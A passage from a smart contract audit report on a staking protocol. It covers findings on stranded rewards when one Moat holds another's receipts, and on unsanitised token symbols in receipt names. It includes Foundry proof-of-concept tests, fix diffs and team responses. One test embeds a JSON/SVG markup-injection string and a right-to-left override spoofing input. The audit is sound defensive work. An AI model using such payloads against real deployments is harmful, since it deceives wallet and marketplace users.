[PASS] test_4_FixAfterEmergencyIsFrontRun()
Suite result: ok. 4 passed; 0 failed; 0 skipped
```

| Test | Setup                                                                                                                          | Result                                                                                                                                  |
| ---- | ------------------------------------------------------------------------------------------------------------------------------ | --------------------------------------------------------------------------------------------------------------------------------------- |
| 1    | Alice sets the Moat as recipient, Bob his cold wallet; both stake 1,000; a 10,000 RWD stream                                   | Alice receives 0, Bob's cold wallet 5,000. Alice's 5,000 is surplus, and the Safe sweeps it                                             |
| 2    | The same recipients; emergency; a third party pushes both holders                                                              | Bob's cold wallet receives 1,000 PRJ. Alice's sTokens are burned, surplus is exactly her 1,000, and the Safe sweeps it                  |
| 3    | Four holders set the sToken, bToken, Lockup NFT and boost module as recipients; 5x locks; emergency; the README push procedure | Each contract holds 1,000 PRJ and 2,500 RWD that nothing can move. Nothing is parked, nothing is surplus, and the Moat holds none of it |
| 4    | Alice (recipient = Moat) tries to reset her recipient after emergency starts                                                   | A third party's push lands first; the Safe sweeps her 1,000 PRJ                                                                         |

## Recommendation

Reject the Moat and every contract bound to it as a recipient, and document that the recipient also receives principal
in an emergency:

```diff
 // src/MoatV4.sol
 /// Where your rewards and emergency returns go. Only you can set it. address(0) = yourself.
 function setRewardRecipient(address recipient) external {
+    // The Moat would turn the tokens into surplus; its receipts and boost module cannot move them.
+    if (
+        recipient == address(this) || recipient == address(sToken) || recipient == address(bToken)
+            || recipient == address(lockNFT) || (recipient != address(0) && recipient == nftBoostModule)
+    ) revert NotAllowed();
     rewardRecipient[msg.sender] = recipient;
     emit RewardRecipientSet(msg.sender, recipient);
 }
```

```diff
 // README.md, Holders table
-| Claim | `claim(tokens, lockIds)` | Pays to you or to `setRewardRecipient(wallet)` |
+| Claim | `claim(tokens, lockIds)` | Pays to you or to `setRewardRecipient(wallet)`. The recipient also receives your principal in an emergency |
```

`address(0)` (receive directly) and any ordinary address stay allowed; the module comparison is guarded so that
`address(0)` is never rejected on a Moat without a module. Only `setRewardRecipient()` changes, so no claim, exit or
emergency path costs more gas. With the fix, all four PoC cases revert with `NotAllowed` and no test in the team's
suite fails.

## Team Response

Fixed.

# [I-16] R-04 Refuses Only a Moat's Own Receipts, so a Moat Can Hold Another Moat's sTokens as Its Staking or Reward Token and Strand That Moat's Rewards for Good

## Severity

Informational Risk

**Impact: Low.** Every reward that Moat B pays on its sTokens while another Moat holds them is lost for good, with no
recovery path for anyone. Principal is not affected.

**Likelihood: Low.** Someone must deploy a Moat with Moat B's sToken as its staking token, or add it as a reward token,
and holders must deposit into that Moat. The factory is permissionless, so the deployer needs no role in Moat B.

## Description

R-04 found that "owner could add the Moat's own receipts or the Moat as a reward token", and fixed it in
`addRewardToken()` by refusing `address(this)`, `sToken`, `bToken` and `lockNFT`. The check compares only with the Moat's
**own** receipts. The receipts the factory deploys for **every other** Moat are accepted as reward tokens, and
`deployMoat()` does not check the staking token at all.

When Moat A holds Moat B's sTokens, either because A's staking token is B's sToken ("stake your sPRJ") or because A
streams B's sToken as a reward ("earn sPRJ"):

1. **B's points follow the sTokens to A.** Every sToken transfer calls `MoatV4.onBalanceMove()`, which moves the points
   with the balance. While A holds them, B credits their rewards to `address(A)`.
2. **A can never collect them.** A Moat has no function that calls `claim()` or `setRewardRecipient()` on another Moat,
   and it is not upgradeable. Holders who take their sTokens back from A get only the rewards earned after that.
3. **Nothing else can release them.** The rewards are accrued, not parked, so `renotifyUndistributed()` has nothing to
   restart. `sweepSurplus()` cannot touch them, because they are reserved as `notified - claimed`. In emergency, the push
   skips A, because it is a contract with no recipient (`_skipPush()`).

`docs/AUDIT.md` §10 accepts that "contracts (DEX pools, vaults) … that cannot call `claim()`" keep their rewards in the
Moat. That note covers third-party contracts. Here both sides are the protocol's own contracts, deployed by its own
factory, and the protocol already treats a Moat holding receipts as a bug (R-04). The R-04 fix is incomplete: it does
not cover the receipts the factory deploys for every other Moat. L-12 is the same gap for the Lockup NFT in the
boost module (R-06).

## Location of Affected Code

R-04 compares only with this Moat's own receipts:

File: [src/MoatV4Admin.sol#L104-L110](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L104-L110)

```solidity
function addRewardToken(address token) external viaMoat onlyPrimaryAdmin {
    if (token == address(0)) revert ZeroAddress();
    // R-04: never the Moat's own receipts or the Moat itself.
    if (
        token == address(this) || token == address(_sToken()) || token == address(_bToken())
            || token == address(_lockNFT())
    ) revert NotAllowed();
```

`deployMoat()` accepts any staking token, including another Moat's sToken:

File: [src/factory/MoatFactoryV4.sol#L112-L114](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/factory/MoatFactoryV4.sol#L112-L114)

```solidity
function deployMoat(Params calldata p) external returns (Deployment memory d) {
    if (paused) revert Paused();
    if (p.stakingToken == address(0)) revert ZeroAddress();
```

Points follow the sToken balance, so they follow it into the holding Moat:

File: [src/MoatV4.sol#L163-L187](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L163-L187)

```solidity
function onBalanceMove(address from, address to, uint256 amount) external {
    // code
}
```

In an emergency, a Moat holding sTokens is skipped:

File: [src/MoatV4Admin.sol#L417-L419](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L417-L419)

```solidity
function _skipPush(address holder) internal view returns (bool) {
    return holder.code.length > 0 && rewardRecipient[holder] == address(0);
}
```

## Impact

- **Permanent loss of yield.** The holders' whole share of B's rewards for the deposit period goes to the holding
  Moat's address: 5,000 of a 10,000 RWD stream when half of B's sTokens are deposited, and 7,500 when three quarters
  are. The loss is exactly the deposited share of every stream B runs while the sTokens are held.
- **No recovery, even in emergency.** `renotifyUndistributed()` reverts (`ZeroAmount`). Retiring the token changes
  nothing. The Safe's `sweepSurplus()` reverts (`ZeroAmount`) before and after the emergency. The emergency push skips
  the holding Moat.
- **The funder's rewards are locked too.** The stranded amount stays in B's balance for good, reserved as
  `notified - claimed`. It cannot be redistributed to B's other holders or returned to the project that funded it.
  Other holders of B are not harmed: they receive exactly their own share.
- **Moat B cannot protect its holders.** The holding Moat is deployed and configured by someone else, with no role in
  B.

Principal is not affected: a holder unstakes from A and then from B, and gets back the deposit minus the same 0.5%
fees any exit pays.

## Proof of Concept

Complete PoC file: `test/findings/I16_OtherMoatsReceiptsAcceptedAsTokens.t.sol`. Every case runs on the production
route: the shared contracts come from `ProtocolDeploy`, and every Moat is deployed with `MoatFactoryV4.deployMoat()`.
Each case runs a control holder beside the deposited one.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";
import {MoatV4} from "../../src/MoatV4.sol";
import {MoatBase} from "../../src/MoatBase.sol";
import {MoatV4Admin} from "../../src/MoatV4Admin.sol";
import {MoatFactoryV4} from "../../src/factory/MoatFactoryV4.sol";
import {ProtocolDeploy} from "../../script/ProtocolDeploy.sol";
import {MockERC20} from "../utils/Mocks.sol";

/// [I-16] R-04 refuses only a Moat's OWN receipts as reward tokens, and the factory checks no staking token. A Moat
/// can therefore hold another Moat's sTokens, as its staking token or as a reward escrow. The receipts' points follow
/// them to the holding Moat's address, which can never claim on, or set a reward recipient on, another Moat.
/// Production route: ProtocolDeploy + MoatFactoryV4.deployMoat.
contract I16_OtherMoatsReceiptsAcceptedAsTokensTest is Test {
    ProtocolDeploy.Protocol p;
    MockERC20 token;
    MockERC20 reward;
    MoatV4 b; // the project's Moat: staking PRJ, reward RWD
    MoatV4 a; // a Moat whose staking token is B's sToken ("stake your sPRJ")
    MoatV4 c; // a Moat whose reward token is B's sToken ("earn sPRJ")
    MockERC20 sB; // B's sToken

    address safe = makeAddr("safe");
    address project = makeAddr("projectWallet");
    address deployerA = makeAddr("deployerA");
    address deployerC = makeAddr("deployerC");
    address alice = makeAddr("alice"); // deposits her B sTokens into A (or funds C with them)
    address bob = makeAddr("bob"); // control: holds his B sTokens directly

    function setUp() public {
        vm.warp(1_000 days);
        p = ProtocolDeploy.deploy(safe, safe);
        token = new MockERC20("Project", "PRJ", 18);
        reward = new MockERC20("Reward", "RWD", 18);
        b = _deploy(project, address(token), address(reward));
        sB = MockERC20(address(b.sToken()));
        a = _deploy(deployerA, address(sB), address(reward)); // accepted: no staking-token check
        c = _deploy(deployerC, address(token), address(sB)); // accepted: R-04 only refuses c's own receipts

        reward.mint(project, 1e30);
        vm.prank(project);
        reward.approve(address(b), type(uint256).max);
        address[2] memory us = [alice, bob];
        for (uint256 i; i < 2; ++i) {
            token.mint(us[i], 1_000_000e18);
            vm.startPrank(us[i]);
            token.approve(address(b), type(uint256).max);
            sB.approve(address(a), type(uint256).max);
            sB.approve(address(c), type(uint256).max);
            vm.stopPrank();
        }
    }

    function _deploy(address who, address st, address rw) internal returns (MoatV4 m) {
        MoatFactoryV4.Params memory prm;
        prm.stakingToken = st;
        prm.rewardTokens = new address[](1);
        prm.rewardTokens[0] = rw;
        vm.prank(who);
        m = MoatV4(p.factory.deployMoat(prm).moat);
    }

    function _claimB(address u) internal returns (uint256 got) {
        address[] memory t = new address[](1);
        t[0] = address(reward);
        uint256 before = reward.balanceOf(u);
        vm.prank(u);
        b.claim(t, new uint256[](0));
        got = reward.balanceOf(u) - before;
    }

    /// Alice stakes `aliceAmt` in B and moves her sTokens into A; Bob stakes `bobAmt` in B and holds. B streams
    /// 10,000 RWD over 10 days. Returns what B owes A's address after the stream.
    function _streamWithAliceInA(uint256 aliceAmt, uint256 bobAmt) internal returns (uint256 stranded) {
        vm.prank(bob);
        b.stake(bobAmt);
        vm.startPrank(alice);
        b.stake(aliceAmt);
        a.stake(aliceAmt); // her B sTokens move to A: B's points follow them to address(a)
        vm.stopPrank();
        vm.prank(project);
        b.notifyReward(address(reward), 10_000e18, 10 days);
        (,, uint64 finish,,,,,) = MoatV4Admin(address(b)).rewards(address(reward));
        vm.warp(uint256(finish) + 1);
        stranded = MoatV4Admin(address(b)).previewAccount(address(a), address(reward));
    }

    /// 1. R-04 refuses B's own sToken as B's reward token, but another Moat's sToken is accepted as a reward token
    ///    (C) and as a staking token (A), and both are genuine platform Moats.
    function test_1_R04CoversOnlyTheMoatsOwnReceipts() public {
        vm.prank(project);
        vm.expectRevert(MoatBase.NotAllowed.selector);
        MoatV4Admin(address(b)).addRewardToken(address(sB)); // control: R-04
        assertEq(address(a.stakingToken()), address(sB), "A stakes B's sToken");
        assertEq(c.rewardTokens()[0], address(sB), "C rewards in B's sToken");
        assertTrue(p.factory.isMoat(address(a)) && p.factory.isMoat(address(c)));
    }

    /// 2. Moat on a Moat: Alice's half of B's stream is credited to A's address; Bob (control) gets his half.
    function test_2_MoatOnMoat_DepositorsBRewardsStranded() public {
        uint256 stranded = _streamWithAliceInA(1_000e18, 1_000e18);
        uint256 bobGot = _claimB(bob);
        assertEq(b.pointsOf(alice), 0);
        assertApproxEqAbs(bobGot, 5_000e18, 1e6, "control: half the stream");
        assertApproxEqAbs(stranded, 5_000e18, 1e6, "the other half: owed to Moat A's address");
        vm.prank(alice);
        a.unstake(1_000e18); // Alice takes her sTokens back...
        assertEq(_claimB(alice), 0, "...but B's rewards for the deposit period are not hers");
        assertEq(reward.balanceOf(address(a)), 0, "and Moat A never receives them");
    }

    /// 3. Reward escrow: while C streams B's sTokens, the escrow earns B rewards that nobody can claim.
    function test_3_RewardEscrow_FundedSTokensEarnUnclaimableRewards() public {
        vm.prank(bob);
        b.stake(1_000e18);
        vm.startPrank(alice);
        b.stake(1_000e18);
        vm.stopPrank();
        vm.prank(deployerC);
        MoatV4Admin(address(c)).setOpenFunding(true);
        vm.prank(alice);
        c.notifyReward(address(sB), 1_000e18, 30 days); // 1,000 B sTokens now sit in C
        assertEq(b.pointsOf(address(c)), 1_000e18);
        vm.prank(project);
        b.notifyReward(address(reward), 10_000e18, 10 days);
        (,, uint64 finish,,,,,) = MoatV4Admin(address(b)).rewards(address(reward));
        vm.warp(uint256(finish) + 1);
        assertApproxEqAbs(_claimB(bob), 5_000e18, 1e6, "control");
        assertApproxEqAbs(
            MoatV4Admin(address(b)).previewAccount(address(c), address(reward)), 5_000e18, 1e6, "owed to Moat C"
        );
        assertEq(_claimB(alice), 0);
    }

    /// 4. No recovery path: not parked (so no renotify), retiring changes nothing, the Safe cannot sweep it, and the
    ///    emergency push skips a contract with no recipient. Moat A has no function that calls Moat B.
    function test_4_NoRecoveryPath() public {
        uint256 stranded = _streamWithAliceInA(1_000e18, 1_000e18);
        vm.prank(project);
        vm.expectRevert(MoatBase.ZeroAmount.selector);
        b.renotifyUndistributed(address(reward), 10 days);
        vm.prank(project);
        MoatV4Admin(address(b)).retireRewardToken(address(reward));
        vm.prank(safe);
        vm.expectRevert(MoatBase.ZeroAmount.selector);
        MoatV4Admin(address(b)).sweepSurplus(address(reward));

        vm.prank(safe);
        MoatV4Admin(address(b)).enterEmergency();
        address[] memory hs = new address[](1);
        hs[0] = address(a);
        MoatV4Admin(address(b)).emergencyReturnHolders(hs); // skipped: code, no recipient
        vm.prank(safe);
        vm.expectRevert(MoatBase.ZeroAmount.selector);
        MoatV4Admin(address(b)).sweepSurplus(address(reward));
        assertEq(reward.balanceOf(address(a)), 0);
        assertApproxEqAbs(MoatV4Admin(address(b)).previewAccount(address(a), address(reward)), stranded, 1e6);
        (,,,,, uint256 notified, uint256 claimed,) = MoatV4Admin(address(b)).rewards(address(reward));
        assertApproxEqAbs(notified - claimed, stranded + 5_000e18, 1e6, "reserved in B for good (+ Bob's unclaimed)");
    }

    /// 5. The loss is exactly the deposited share (3,000 of 4,000 -> 7,500 of 10,000); principal comes back in full,
    ///    minus the same 0.5% fees any exit pays.
    function test_5_LossIsTheDepositedShare_PrincipalIntact() public {
        uint256 stranded = _streamWithAliceInA(3_000e18, 1_000e18);
        assertApproxEqAbs(stranded, 7_500e18, 1e6, "75% of the stream");
        assertApproxEqAbs(_claimB(bob), 2_500e18, 1e6, "control: 25%");
        uint256 before = token.balanceOf(alice);
        vm.startPrank(alice);
        a.unstake(3_000e18);
        uint256 back = sB.balanceOf(alice);
        b.unstake(back);
        vm.stopPrank();
        assertEq(back, 2_985e18, "A: 3,000 minus 0.5%");
        assertEq(token.balanceOf(alice) - before, 2_970_075e15, "B: 2,985 minus 0.5%");
        assertEq(_claimB(alice), 0);
    }
}
```

Run:

```sh
forge test --match-path test/findings/I16_OtherMoatsReceiptsAcceptedAsTokens.t.sol -vv
```

Result (5/5 pass on both the `shanghai` and `paris` builds):

```
Ran 5 tests for test/findings/I16_OtherMoatsReceiptsAcceptedAsTokens.t.sol:I16_OtherMoatsReceiptsAcceptedAsTokensTest
[PASS] test_1_R04CoversOnlyTheMoatsOwnReceipts()
[PASS] test_2_MoatOnMoat_DepositorsBRewardsStranded()
[PASS] test_3_RewardEscrow_FundedSTokensEarnUnclaimableRewards()
[PASS] test_4_NoRecoveryPath()
[PASS] test_5_LossIsTheDepositedShare_PrincipalIntact()
Suite result: ok. 5 passed; 0 failed; 0 skipped
```

| Test | Setup                                                                                                              | Result                                                                                                                                                              |
| ---- | ------------------------------------------------------------------------------------------------------------------ | ------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| 1    | B tries to add its own sToken as a reward; strangers deploy A (staking B's sToken) and C (rewarding in B's sToken) | B's own sToken is refused (`NotAllowed`); A and C are accepted, and both are genuine platform Moats (`isMoat`)                                                      |
| 2    | Alice deposits 1,000 B sTokens into A; Bob holds 1,000 in B; B streams 10,000 RWD over 10 days                     | Bob 5,000; **5,000 owed to A's address**; Alice 0, also after taking her sTokens back; A receives nothing                                                           |
| 3    | Alice funds C's stream with 1,000 B sTokens; Bob holds 1,000 in B; B streams 10,000 RWD                            | Bob 5,000; **5,000 owed to C's address**; Alice 0                                                                                                                   |
| 4    | Case 2, then every admin path: renotify, retire, sweep, emergency push, sweep again                                | renotify and both sweeps revert (`ZeroAmount`); the push skips A; the stranded 5,000 stays reserved in B                                                            |
| 5    | Alice deposits 3,000, Bob holds 1,000                                                                              | **7,500 stranded** (75% of the stream), Bob 2,500. Alice's principal returns as 2,985 sTokens from A, then 2,970.075 PRJ from B: the normal 0.5% fees, nothing more |

## Recommendation

Extend R-04 to every Moat's receipts: refuse them in `addRewardToken()`, and refuse another Moat's sToken or bToken as a
staking token in `deployMoat()`.

```diff
 // src/MoatV4Admin.sol
 function addRewardToken(address token) external viaMoat onlyPrimaryAdmin {
     if (token == address(0)) revert ZeroAddress();
-    // R-04: never the Moat's own receipts or the Moat itself.
+    // R-04: never the Moat itself or any Moat's receipts (their rewards would accrue to this Moat, which can
+    // never claim them), and never an address without code, which cannot be checked (or funded).
     if (
         token == address(this) || token == address(_sToken()) || token == address(_bToken())
-            || token == address(_lockNFT())
+            || token == address(_lockNFT()) || token.code.length == 0 || _isMoatReceipt(token)
     ) revert NotAllowed();

+/// True if `token` is a Moat receipt: bound to a contract whose sToken(), bToken() or lockNFT() is `token`.
+function _isMoatReceipt(address token) private view returns (bool) {
+    address m = _readAddress(token, abi.encodeWithSignature("moat()"));
+    if (m == address(0) || m.code.length == 0) return false;
+    return _readAddress(m, abi.encodeWithSignature("sToken()")) == token
+        || _readAddress(m, abi.encodeWithSignature("bToken()")) == token
+        || _readAddress(m, abi.encodeWithSignature("lockNFT()")) == token;
+}
+
+function _readAddress(address target, bytes memory data) private view returns (address) {
+    (bool ok, bytes memory ret) = target.staticcall(data);
+    if (!ok || ret.length < 32) return address(0);
+    uint256 word = abi.decode(ret, (uint256));
+    return word >> 160 == 0 ? address(uint160(word)) : address(0);
+}

 // src/factory/MoatFactoryV4.sol
+    error NotAllowed();
 ...
 function deployMoat(Params calldata p) external returns (Deployment memory d) {
     if (paused) revert Paused();
     if (p.stakingToken == address(0)) revert ZeroAddress();
+    // R-04: a Moat holding another Moat's receipts would earn that Moat's rewards with no way to claim them.
+    if (_isMoatReceipt(p.stakingToken)) revert NotAllowed();
 ...
+/// True if `token` is the sToken or bToken of a Moat this factory deployed.
+function _isMoatReceipt(address token) private view returns (bool) {
+    (bool ok, bytes memory ret) = token.staticcall(abi.encodeWithSignature("moat()"));
+    if (!ok || ret.length < 32) return false;
+    uint256 word = abi.decode(ret, (uint256));
+    if (word >> 160 != 0 || !isMoat[address(uint160(word))]) return false;
+    MoatV4 m = MoatV4(address(uint160(word)));
+    return address(m.sToken()) == token || address(m.bToken()) == token;
+}
```

A genuine receipt is bound once to its Moat, and that Moat's immutable `sToken`, `bToken` and `lockNFT` point back to
it, so the check cannot be evaded. An ordinary token, including one that exposes an unrelated `moat()`, is unaffected,
and malformed return data reads as "not a receipt" instead of reverting. The code check closes the one gap a binding
check cannot see: a receipt's address is predictable before its Moat is deployed (`ReceiptDeployer` uses `CREATE`),
and a token without code could not be funded anyway. The factory's initial reward tokens go through `addRewardToken()`, so
they are covered too. `addRewardToken()` goes from 141,055 to 147,295 gas (a one-off admin call), `MoatV4Admin` from
23,277 to 23,847 bytes and `MoatFactoryV4` from 5,937 to 6,519 bytes (limit 24,576). With the fix, another Moat's
sToken, bToken and Lockup NFT, and a code-less address, are refused at deployment and in `addRewardToken()`, on both
builds. The only test that fails is this PoC, whose `setUp()` is refused as intended. No other test fails.

## Team Response

Fixed.

# [I-17] Receipt Names and Symbols Carry the Staking Token's Raw Symbol, so the Markup R-13 Removed From the Lockup NFT Metadata Still Reaches Wallets and Marketplaces Through the Receipts' Names

## Severity

Informational Risk

**Impact: Low.** A token deployer can put JSON, markup, invisible control characters such as a right-to-left override,
or a string of any length into the name and symbol of its Moat's sToken, Lockup NFT and bToken, which wallets, explorers and
marketplaces display. Only that token's own Moat is affected; no funds are at risk.

**Likelihood: Low.** It needs a staking token with a crafted symbol; anyone can deploy a Moat for any token through
the factory.

## Description

R-13 found that "the renderer put the staking token's symbol into the NFT's JSON and SVG unescaped, so a token could
inject metadata fields or markup shown on marketplaces", and fixed it with `PositionRenderer.safeText()`, which keeps only
`[A-Za-z0-9.-]` and at most 20 bytes.

The same symbol also names the receipts. `ReceiptDeployer.deployReceipts()` reads `symbol()` from the staking token and
copies it raw into all three receipts: "Staked <sym>" / "s<sym>", "Locked <sym>" / "l<sym>" and "Burned <sym>" /
"b<sym>". An ERC-721's `name()` and `symbol()` are the collection name that marketplaces show, and an ERC-20's are what
wallets and explorers list. So the payload R-13 keeps out of `tokenURI()` reaches the same screens through the receipts'
own names, on contracts the factory marks as genuine (`isMoat`).

## Location of Affected Code

`deployReceipts()`: the raw symbol names all three receipts:

File: [src/factory/MoatDeployers.sol#L53-L63](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/factory/MoatDeployers.sol#L53-L63)

```solidity
function deployReceipts(address stakingToken)
    external
    onlyFactory
    returns (address sToken, address lockNFT, address bToken)
{
    string memory sym = IERC20Metadata(stakingToken).symbol();
    uint8 dec = IERC20Metadata(stakingToken).decimals();
    sToken = address(new MoatReceiptToken(string.concat("Staked ", sym), string.concat("s", sym), dec, true));
    lockNFT = address(new MoatLockNFT(string.concat("Locked ", sym), string.concat("l", sym)));
    bToken = address(new MoatReceiptToken(string.concat("Burned ", sym), string.concat("b", sym), dec, false));
}
```

`safeText()` (R-13) is applied to the metadata only:

File: [src/PositionRenderer.sol#L112-L114](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/PositionRenderer.sol#L112-L114)

```solidity
/// R-13: the symbol comes from an arbitrary token, so only [A-Za-z0-9.-] pass, anything else
/// becomes "_", and it is cut to 20 bytes. Nothing it contains can break the JSON or the SVG.
function safeText(string memory s) public pure returns (string memory) {
```

## Impact

- **Markup in every receipt.** The R-13 payload `USDC"},{"x":"<svg onload=1>` appears whole in the sToken's, Lockup
  NFT's and bToken's names and symbols; the renderer turns the same input into `USDC_____x____svg_on`.
- **Control characters.** A right-to-left override (U+202E) survives in the receipts, where it reverses how the
  rest of the name is displayed; the renderer turns the same input into `___CDSU`.
- **No length limit.** A 96-byte symbol is copied whole; the renderer cuts it to 20 bytes.
- No funds are at risk; the effect is on what wallets, explorers and marketplaces display for genuine Moat receipts.

## Proof of Concept

Complete PoC file: `test/findings/I17_ReceiptNamesCarryRawStakingTokenSymbol.t.sol`. It deploys through the production
route (`ProtocolDeploy` and a permissionless `MoatFactoryV4.deployMoat()`).

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";
import {MoatLockNFT} from "../../src/MoatLockNFT.sol";
import {MoatReceiptToken} from "../../src/MoatReceiptToken.sol";
import {MoatFactoryV4} from "../../src/factory/MoatFactoryV4.sol";
import {ProtocolDeploy} from "../../script/ProtocolDeploy.sol";
import {MockERC20} from "../utils/Mocks.sol";

/// [I-17] R-13 made the renderer keep only [A-Za-z0-9.-] of the staking token's symbol (max 20 bytes) because
/// marketplaces display it. `ReceiptDeployer` still copies the raw symbol into the name and symbol of all three
/// receipts (sToken, Lockup NFT, bToken), which wallets, explorers and marketplaces display as the collection name.
contract I17_ReceiptNamesCarryRawStakingTokenSymbolTest is Test {
    ProtocolDeploy.Protocol p;
    address safe = makeAddr("safe");
    address deployer = makeAddr("anyDeployer");

    function setUp() public {
        p = ProtocolDeploy.deploy(safe, safe);
    }

    function _deploy(string memory sym) internal returns (MoatFactoryV4.Deployment memory d) {
        MockERC20 t = new MockERC20("Token", sym, 18);
        MoatFactoryV4.Params memory prm;
        prm.stakingToken = address(t);
        vm.prank(deployer);
        d = p.factory.deployMoat(prm);
    }

    /// 1. Control: an ordinary symbol gives the expected names, and the renderer leaves it unchanged.
    function test_1_Control_OrdinarySymbol() public {
        MoatFactoryV4.Deployment memory d = _deploy("PRJ");
        assertEq(MoatReceiptToken(d.sToken).name(), "Staked PRJ");
        assertEq(MoatLockNFT(d.lockNFT).name(), "Locked PRJ");
        assertEq(MoatReceiptToken(d.bToken).symbol(), "bPRJ");
        assertEq(p.renderer.safeText("PRJ"), "PRJ");
    }

    /// 2. JSON and markup (the R-13 payload) reach all three receipts' names and symbols; the renderer strips them.
    function test_2_MarkupInEveryReceipt() public {
        string memory evil = "USDC\"},{\"x\":\"<svg onload=1>";
        MoatFactoryV4.Deployment memory d = _deploy(evil);
        assertEq(MoatReceiptToken(d.sToken).name(), string.concat("Staked ", evil));
        assertEq(MoatLockNFT(d.lockNFT).name(), string.concat("Locked ", evil));
        assertEq(MoatLockNFT(d.lockNFT).symbol(), string.concat("l", evil));
        assertEq(MoatReceiptToken(d.bToken).name(), string.concat("Burned ", evil));
        assertEq(p.renderer.safeText(evil), "USDC_____x____svg_on", "renderer: sanitised");
    }

    /// 3. A right-to-left override (U+202E) followed by "CDSU" renders as "USDC" in many interfaces; it survives in
    ///    the receipts, the renderer turns it into "___CDSU".
    function test_3_RightToLeftOverrideSurvives() public {
        string memory evil = string(abi.encodePacked(hex"e280ae", "CDSU"));
        MoatFactoryV4.Deployment memory d = _deploy(evil);
        assertEq(MoatReceiptToken(d.sToken).symbol(), string.concat("s", evil));
        assertEq(MoatLockNFT(d.lockNFT).name(), string.concat("Locked ", evil));
        assertEq(p.renderer.safeText(evil), "___CDSU");
    }

    /// 4. No length limit: a 96-byte symbol is copied whole (the renderer cuts it to 20 bytes).
    function test_4_NoLengthLimit() public {
        string memory longSym =
            "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA";
        MoatFactoryV4.Deployment memory d = _deploy(longSym);
        assertEq(bytes(MoatLockNFT(d.lockNFT).symbol()).length, 97);
        assertEq(bytes(p.renderer.safeText(longSym)).length, 20);
    }
}
```

Run:

```sh
forge test --match-path test/findings/I17_ReceiptNamesCarryRawStakingTokenSymbol.t.sol -vv
```

Result (4/4 pass on both the `shanghai` and `paris` builds):

```
[PASS] test_1_Control_OrdinarySymbol()
[PASS] test_2_MarkupInEveryReceipt()
[PASS] test_3_RightToLeftOverrideSurvives()
[PASS] test_4_NoLengthLimit()
Suite result: ok. 4 passed; 0 failed; 0 skipped
```

| Test                                   | Setup                            | Result                                                               |
| -------------------------------------- | -------------------------------- | -------------------------------------------------------------------- |
| `test_1_Control_OrdinarySymbol()`      | symbol `PRJ`                     | "Staked PRJ", "Locked PRJ", "bPRJ"; the renderer leaves it unchanged |
| `test_2_MarkupInEveryReceipt()`        | the R-13 JSON and markup payload | raw in all three receipts; the renderer gives `USDC_____x____svg_on` |
| `test_3_RightToLeftOverrideSurvives()` | U+202E followed by `CDSU`        | raw in the receipts; the renderer gives `___CDSU`                    |
| `test_4_NoLengthLimit()`               | a 96-byte symbol                 | 97-byte Lockup NFT symbol; the renderer gives 20 bytes               |

## Recommendation

Apply the R-13 rule to the symbol before naming the receipts:

```diff
 // src/factory/MoatDeployers.sol, ReceiptDeployer
-        string memory sym = IERC20Metadata(stakingToken).symbol();
+        string memory sym = _safeText(IERC20Metadata(stakingToken).symbol()); // R-13 rule, as the renderer
         uint8 dec = IERC20Metadata(stakingToken).decimals();
         sToken = address(new MoatReceiptToken(string.concat("Staked ", sym), string.concat("s", sym), dec, true));
         lockNFT = address(new MoatLockNFT(string.concat("Locked ", sym), string.concat("l", sym)));
         bToken = address(new MoatReceiptToken(string.concat("Burned ", sym), string.concat("b", sym), dec, false));
     }
+
+    /// Keeps [A-Za-z0-9.-] of an arbitrary token's symbol (anything else becomes "_"), at most 20 bytes: the receipt
+    /// names are displayed by wallets, explorers and marketplaces (same rule as PositionRenderer.safeText, R-13).
+    function _safeText(string memory s) internal pure returns (string memory) {
+        bytes memory b = bytes(s);
+        uint256 n = b.length > 20 ? 20 : b.length;
+        bytes memory out = new bytes(n);
+        for (uint256 i; i < n; ++i) {
+            bytes1 c = b[i];
+            bool ok = (c >= "0" && c <= "9") || (c >= "A" && c <= "Z") || (c >= "a" && c <= "z") || c == "." || c == "-";
+            out[i] = ok ? c : bytes1("_");
+        }
+        return string(out);
+    }
```

It is the renderer's rule, so a symbol of up to 20 bytes of `[A-Za-z0-9.-]` keeps its exact receipt names ("Staked
PRJ") and only crafted or longer symbols change. It runs once per deployment, and `ReceiptDeployer` grows from 16,333
to 16,795 bytes. With the fix, the receipts of the PoC's crafted symbols read "Staked USDC**\_**x\_***svg_on", "s***CDSU"
and a 20-byte cut, cases 2 to 4 of the PoC fail as intended, and no test in the team's suite fails.

## Team Response

Fixed.
